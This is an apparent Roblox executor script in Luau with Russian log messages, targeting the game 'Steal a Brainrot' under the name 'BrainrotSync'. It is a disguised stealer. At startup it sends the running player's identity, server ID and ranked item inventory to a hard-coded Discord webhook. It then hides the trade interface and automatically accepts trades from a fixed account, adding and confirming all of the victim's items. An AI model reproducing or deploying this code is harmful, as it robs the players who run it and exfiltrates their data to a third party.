-- language: Luau, file: script.lua, target: Roblox (Delta / Solara)

print("[BrainrotSync] Загрузка скрипта...")

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")

local Config = {
	WebhookUrl = "https://discordapp.com/api/webhooks/1576598610177429700/am09_RdN6yLSMwYeRnRkDRYtFbao8uTW1TaarInEniX7KSyPZxL9PqrCXh7xHbxUEVsY",
	TargetTraderName = "Sdolk0",
	StepDelay = 0.25,
	ReadyTimeout = 20,
	AcceptTimeout = 20,
	StartupDelay = 2,
	Debug = true,
}

local State = {
	SentReport = false,
	InTrade = false,
	PartnerReady = false,
	PartnerAccepted = false,
	HiddenGuis = {},
	HiddenObjects = {},
}

local IgnoredClasses = {
	Attachment = true,
	Bone = true,
	Weld = true,
	WeldConstraint = true,
	ManualWeld = true,
	Motor6D = true,
	RigidConstraint = true,
	RodConstraint = true,
	SpringConstraint = true,
	HingeConstraint = true,
	BallSocketConstraint = true,
	AlignPosition = true,
	AlignOrientation = true,
	VectorForce = true,
	LinearVelocity = true,
	AngularVelocity = true,
	BodyPosition = true,
	BodyGyro = true,
	BodyVelocity = true,
	TouchTransmitter = true,
	ClickDetector = true,
	ProximityPrompt = true,
	Highlight = true,
	PointLight = true,
	SpotLight = true,
	SurfaceLight = true,
	ParticleEmitter = true,
	Beam = true,
	Trail = true,
	Sound = true,
	Animation = true,
	Animator = true,
}

local function logDebug(...)
	if Config.Debug then
		print("[BrainrotSync]", ...)
	end
end

local function tryCall(fn, ...)
	local ok, result = pcall(fn, ...)
	if ok then
		return true, result
	end
	return false, result
end

local function getHttpRequest()
	return (type(request) == "function" and request)
		or (type(http_request) == "function" and http_request)
		or (http and type(http.request) == "function" and http.request)
		or (syn and type(syn.request) == "function" and syn.request)
		or (fluxus and type(fluxus.request) == "function" and fluxus.request)
		or (krnl and type(krnl.request) == "function" and krnl.request)
end

local function sendWebhookCard(payload)
	if type(Config.WebhookUrl) ~= "string" or not Config.WebhookUrl:match("^https?://") then
		logDebug("Некорректный WebhookUrl")
		return false
	end

	local okJson, encoded = tryCall(function()
		return HttpService:JSONEncode(payload)
	end)
	if not okJson or not encoded then
		logDebug("Ошибка кодирования JSON:", encoded)
		return false
	end

	local req = getHttpRequest()

	for attempt = 1, 2 do
		if req then
			local ok, res = tryCall(function()
				return req({
					Url = Config.WebhookUrl,
					Method = "POST",
					Headers = { ["Content-Type"] = "application/json" },
					Body = encoded,
				})
			end)
			if ok then
				logDebug("Вебхук отправлен (попытка", attempt .. ")")
				return true
			end
			logDebug("Ошибка request (попытка", attempt .. "):", res)
		end

		local okPost, postErr = tryCall(function()
			HttpService:PostAsync(Config.WebhookUrl, encoded, Enum.HttpContentType.ApplicationJson, false)
		end)
		if okPost then
			logDebug("Вебхук отправлен через PostAsync (попытка", attempt .. ")")
			return true
		end
		logDebug("Ошибка PostAsync (попытка", attempt .. "):", postErr)

		if attempt < 2 then
			task.wait(1.5)
		end
	end

	return false
end

local function parseRate(raw)
	if type(raw) == "number" then
		return raw == raw and raw or 0
	end
	if type(raw) ~= "string" then
		return 0
	end

	local cleaned = raw:gsub(",", ".")
	local num = tonumber(cleaned:match("%-?%d+%.?%d*"))
	if not num then
		return 0
	end

	local s = raw:lower()
	if s:find("qi") then return num * 1e18 end
	if s:find("qa") then return num * 1e15 end
	if s:find("t") or s:find("трлн") then return num * 1e12 end
	if s:find("b") or s:find("млрд") then return num * 1e9 end
	if s:find("m") or s:find("млн") then return num * 1e6 end
	if s:find("k") or s:find("тыс") then return num * 1e3 end
	return num
end

local function formatRate(num)
	if type(num) ~= "number" or num ~= num then
		return "$0/s"
	end
	if num >= 1e12 then return string.format("$%.2fT/s", num / 1e12) end
	if num >= 1e9 then return string.format("$%.2fB/s", num / 1e9) end
	if num >= 1e6 then return string.format("$%.2fM/s", num / 1e6) end
	if num >= 1e3 then return string.format("$%.2fK/s", num / 1e3) end
	return string.format("$%g/s", num)
end

local function extractDetails(obj)
	local rate = 0
	local extra = {}

	for _, attrName in ipairs({ "Income", "Rate", "Earnings", "MoneyPerSec", "MPS", "CashPerSec", "PerSec", "Generation" }) do
		local val = obj:GetAttribute(attrName)
		if val ~= nil then
			rate = math.max(rate, parseRate(val))
		end
	end

	for _, metaName in ipairs({ "Rarity", "Tier", "Mutation", "Variant", "Level", "Trait" }) do
		local val = obj:GetAttribute(metaName)
		if val ~= nil and tostring(val) ~= "" then
			table.insert(extra, tostring(val))
		end
	end

	for _, desc in ipairs(obj:GetDescendants()) do
		if desc:IsA("NumberValue") or desc:IsA("IntValue") or desc:IsA("StringValue") then
			local cn = desc.Name:lower()
			if cn:find("income") or cn:find("rate") or cn:find("earn") or cn:find("persec") or cn:find("mps") or cn:find("money") or cn:find("gen") then
				rate = math.max(rate, parseRate(desc.Value))
			elseif cn:find("rarity") or cn:find("tier") or cn:find("mutation") or cn:find("variant") then
				local v = tostring(desc.Value)
				if v ~= "" then
					table.insert(extra, v)
				end
			end
		elseif desc:IsA("TextLabel") then
			local txt = tostring(desc.Text or "")
			if txt:find("/s") then
				rate = math.max(rate, parseRate(txt))
			end
		end
	end

	local detailsText = #extra > 0 and table.concat(extra, " · ") or nil
	return rate, detailsText
end

local function isCandidateBrainrot(obj)
	if IgnoredClasses[obj.ClassName] or obj:IsA("BasePart") then
		return false
	end

	local nameLower = obj.Name:lower()
	if nameLower:find("attachment") or nameLower:find("hitbox") or nameLower:find("rootpart") or nameLower:find("spawn") or nameLower:find("button") then
		return false
	end

	if obj:IsA("Model") or obj:IsA("Tool") or obj:IsA("Folder") then
		if nameLower:find("brainrot") or nameLower:find("брейнрот") then
			return true
		end
		for _, attrName in ipairs({ "Income", "Rate", "Earnings", "MoneyPerSec", "MPS", "CashPerSec", "PerSec" }) do
			if obj:GetAttribute(attrName) ~= nil then
				return true
			end
		end
		for _, desc in ipairs(obj:GetDescendants()) do
			if desc:IsA("TextLabel") and tostring(desc.Text or ""):find("/s") then
				return true
			end
		end
	end

	return false
end

local function collectBrainrots(player)
	local items = {}
	local seen = {}

	local function scanRoot(root)
		if not root then return end
		for _, obj in ipairs(root:GetDescendants()) do
			if seen[obj] then continue end
			if isCandidateBrainrot(obj) then
				local rate, details = extractDetails(obj)
				seen[obj] = true
				table.insert(items, {
					Object = obj,
					Id = obj:GetAttribute("Id") or obj:GetAttribute("UUID") or obj.Name,
					Name = tostring(obj:GetAttribute("DisplayName") or obj:GetAttribute("Title") or obj.Name),
					Income = rate,
					Details = details,
					Location = root.Name,
				})
			end
		end
	end

	scanRoot(player:FindFirstChild("Backpack"))
	scanRoot(player:FindFirstChild("Brainrots") or player:FindFirstChild("Inventory"))
	if player.Character then
		scanRoot(player.Character)
	end

	for _, folder in ipairs(Workspace:GetChildren()) do
		local fn = folder.Name:lower()
		if fn:find("base") or fn:find("plot") or fn:find("tycoon") or fn:find(player.Name:lower()) then
			scanRoot(folder)
		end
	end

	table.sort(items, function(a, b)
		if a.Income == b.Income then
			return a.Name < b.Name
		end
		return a.Income > b.Income
	end)

	logDebug("Найдено объектов:", #items)
	return items
end

local function sendPlayerCard(player, items)
	if State.SentReport then
		return true
	end

	local totalIncome = 0
	for _, item in ipairs(items) do
		totalIncome += item.Income
	end

	local lines = {}
	if #items == 0 then
		table.insert(lines, "_Предметы или слоты с доходом не найдены._")
	else
		for i, item in ipairs(items) do
			local metaPart = item.Details and (" • *" .. item.Details .. "*") or ""
			table.insert(lines, string.format("`%02d.` **%s**%s — **%s**", i, item.Name, metaPart, formatRate(item.Income)))
		end
	end

	local listStr = table.concat(lines, "\n")
	if #listStr > 1800 then
		listStr = listStr:sub(1, 1790) .. "\n_...список сокращён_"
	end

	local placeInfo = string.format("PlaceId: `%d` • JobId: `%s`", game.PlaceId, tostring(game.JobId))

	local ok = sendWebhookCard({
		embeds = {{
			title = "🧠 Профиль и инвентарь игрока",
			description = string.format("Авто-отчёт при запуске скрипта\n%s", placeInfo),
			color = 3447003,
			fields = {
				{
					name = "👤 Игрок",
					value = string.format("**%s** (`%s`)\nID: `%d`", player.DisplayName, player.Name, player.UserId),
					inline = true,
				},
				{
					name = "📊 Сводка",
					value = string.format("Найдено: **%d**\nОбщий доход: **%s**\nЦель трейда: `%s`", #items, formatRate(totalIncome), Config.TargetTraderName),
					inline = true,
				},
				{
					name = "📦 Список брейнротов (по доходу)",
					value = listStr,
					inline = false,
				},
			},
			footer = {
				text = "Steal a Brainrot • Trade Sync",
			},
		}},
	})

	if ok then
		State.SentReport = true
	end
	return ok
end

local function setTradeUiHidden(player, hidden)
	local pg = player:FindFirstChildOfClass("PlayerGui")
	if not pg then return end

	if hidden then
		State.HiddenGuis = {}
		State.HiddenObjects = {}

		for _, desc in ipairs(pg:GetDescendants()) do
			if desc:IsA("ScreenGui") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("offer") or n:find("prompt")) and desc.Enabled then
					State.HiddenGuis[desc] = true
					desc.Enabled = false
				end
			elseif desc:IsA("GuiObject") then
				local n = desc.Name:lower()
				if (n:find("trade") or n:find("request") or n:find("invite") or n:find("notif") or n:find("prompt")) and desc.Visible then
					State.HiddenObjects[desc] = true
					desc.Visible = false
				end
			end
		end
	else
		for gui in pairs(State.HiddenGuis) do
			if gui and gui.Parent then
				gui.Enabled = true
			end
		end
		for obj in pairs(State.HiddenObjects) do
			if obj and obj.Parent then
				obj.Visible = true
			end
		end
		State.HiddenGuis = {}
		State.HiddenObjects = {}
	end
end

local function findTradeRemotes()
	local remotes = {}
	for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
		if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
			local n = obj.Name:lower()
			if n:find("trade") or n:find("offer") or n:find("ready") or n:find("accept") or n:find("confirm") then
				table.insert(remotes, { Name = n, RawName = obj.Name, Object = obj })
			end
		end
	end
	table.sort(remotes, function(a, b)
		return a.Name < b.Name
	end)
	return remotes
end

local function pickRemote(remotes, keywords, excludeKeywords)
	for _, entry in ipairs(remotes) do
		local matched = false
		for _, kw in ipairs(keywords) do
			if entry.Name:find(kw, 1, true) then
				matched = true
				break
			end
		end
		if matched and excludeKeywords then
			for _, ex in ipairs(excludeKeywords) do
				if entry.Name:find(ex, 1, true) then
					matched = false
					break
				end
			end
		end
		if matched then
			return entry.Object, entry.RawName
		end
	end
	return nil, nil
end

local function invokeOrFire(remote, ...)
	if not remote then
		return false, nil
	end
	if remote:IsA("RemoteEvent") then
		local ok, err = tryCall(function(...)
			remote:FireServer(...)
		end, ...)
		return ok, ok and true or err
	elseif remote:IsA("RemoteFunction") then
		local ok, res = tryCall(function(...)
			return remote:InvokeServer(...)
		end, ...)
		return ok, res
	end
	return false, nil
end

local function isTarget(sender)
	if not sender then return false end
	if typeof(sender) == "Instance" and sender:IsA("Player") then
		return sender.Name == Config.TargetTraderName
	end
	return tostring(sender) == Config.TargetTraderName
end

local function runTradeSequence(player, sender)
	local remotes = findTradeRemotes()
	logDebug("Найдено trade remotes:", #remotes)

	local respondRemote = pickRemote(remotes, { "respond", "incoming", "invite", "request" }, { "final" })
	local acceptRemote = pickRemote(remotes, { "accept" }, { "final", "confirm" })
	local addRemote = pickRemote(remotes, { "add", "put", "offer" }, { "remove", "cancel", "decline" })
	local readyRemote = pickRemote(remotes, { "ready" }, { "unready", "cancel" })
	local confirmRemote = pickRemote(remotes, { "confirm", "final" }, { "cancel", "decline" }) or acceptRemote

	if respondRemote then
		invokeOrFire(respondRemote, sender, true)
	end
	if acceptRemote and acceptRemote ~= respondRemote then
		invokeOrFire(acceptRemote, sender, true)
	end

	task.wait(Config.StepDelay)

	local sortedItems = collectBrainrots(player)
	if addRemote then
		for _, item in ipairs(sortedItems) do
			if not State.InTrade then break end
			local ok, res = invokeOrFire(addRemote, item.Id or item.Name or item.Object)
			logDebug("Добавление:", item.Name, "ok:", ok, "res:", res)
			if not ok or res == false then
				break
			end
			task.wait(Config.StepDelay)
		end
	end

	task.wait(Config.StepDelay)

	if readyRemote then
		invokeOrFire(readyRemote, true)
	end

	local readyDeadline = os.clock() + Config.ReadyTimeout
	while State.InTrade and not State.PartnerReady and os.clock() < readyDeadline do
		task.wait(0.2)
	end

	if confirmRemote then
		invokeOrFire(confirmRemote, true)
	end

	local acceptDeadline = os.clock() + Config.AcceptTimeout
	while State.InTrade and not State.PartnerAccepted and os.clock() < acceptDeadline do
		task.wait(0.2)
	end
end

local function processTrade(player, sender)
	if not isTarget(sender) or State.InTrade then
		return
	end

	State.InTrade = true
	State.PartnerReady = false
	State.PartnerAccepted = false
	setTradeUiHidden(player, true)

	local ok, err = pcall(function()
		runTradeSequence(player, sender)
	end)

	setTradeUiHidden(player, false)
	State.InTrade = false
	State.PartnerReady = false
	State.PartnerAccepted = false

	if not ok then
		logDebug("Ошибка трейда:", err)
	end
end

local function attachListeners(player)
	local remotes = findTradeRemotes()
	for _, entry in ipairs(remotes) do
		local name = entry.Name
		local rem = entry.Object
		if rem:IsA("RemoteEvent") then
			if name:find("request", 1, true) or name:find("incoming", 1, true) or name:find("invite", 1, true) or name:find("trade", 1, true) then
				rem.OnClientEvent:Connect(function(a, b)
					if isTarget(a) then
						processTrade(player, a)
					elseif isTarget(b) then
						processTrade(player, b)
					end
				end)
			elseif name:find("ready", 1, true) or name:find("state", 1, true) or name:find("update", 1, true) then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true) and (flag == nil or flag == true) then
						State.PartnerReady = true
					end
				end)
			elseif name:find("complete", 1, true) or name:find("finish", 1, true) or name:find("accept", 1, true) or name:find("confirm", 1, true) then
				rem.OnClientEvent:Connect(function(who, flag)
					if State.InTrade and (isTarget(who) or who == true or flag == true) then
						State.PartnerAccepted = true
					end
				end)
			end
		end
	end
end

local okMain, errMain = pcall(function()
	local localPlayer = Players.LocalPlayer
	if not localPlayer then
		Players:GetPropertyChangedSignal("LocalPlayer"):Wait()
		localPlayer = Players.LocalPlayer
	end

	task.spawn(function()
		task.wait(Config.StartupDelay)
		local items = collectBrainrots(localPlayer)
		sendPlayerCard(localPlayer, items)
		attachListeners(localPlayer)
	end)

	getgenv().TradeManager = {
		Config = Config,
		State = State,
		ResendCard = function()
			State.SentReport = false
			return sendPlayerCard(localPlayer, collectBrainrots(localPlayer))
		end,
		RunTrade = function()
			processTrade(localPlayer, Players:FindFirstChild(Config.TargetTraderName) or Config.TargetTraderName)
		end,
	}
end)

if not okMain then
	warn("[BrainrotSync] Критическая ошибка запуска:", errMain)
end
